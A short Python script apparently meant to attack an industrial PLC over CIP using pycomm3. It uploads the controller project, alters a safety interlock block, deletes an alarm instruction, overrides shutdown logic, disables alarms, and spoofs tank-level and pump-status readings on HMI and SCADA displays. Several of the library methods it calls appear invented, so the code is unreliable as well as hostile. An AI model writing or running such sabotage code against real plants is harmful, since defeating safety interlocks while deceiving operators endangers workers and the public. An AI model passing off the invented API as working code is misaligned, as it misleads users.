from pycomm3 import CIPDriver


def extract_and_tamper_plc(target_ip):
    with CIPDriver(target_ip) as plc:
        project_data = plc.upload_plc_project(target_ip)
        if project_data:
            plc.modify_function_block("SafetyInterlockFB", b"\x90\x00")
            plc.delete_aoi("HighLevelAlarmAOI")
            plc.override_safety_logic("ShutdownGate", False)
            plc.disable_plc_alarm()
            plc.write_hmi_display("Tank_Level_Display", 42.0)
            plc.update_scada_display("Pump_Status_View", 1)
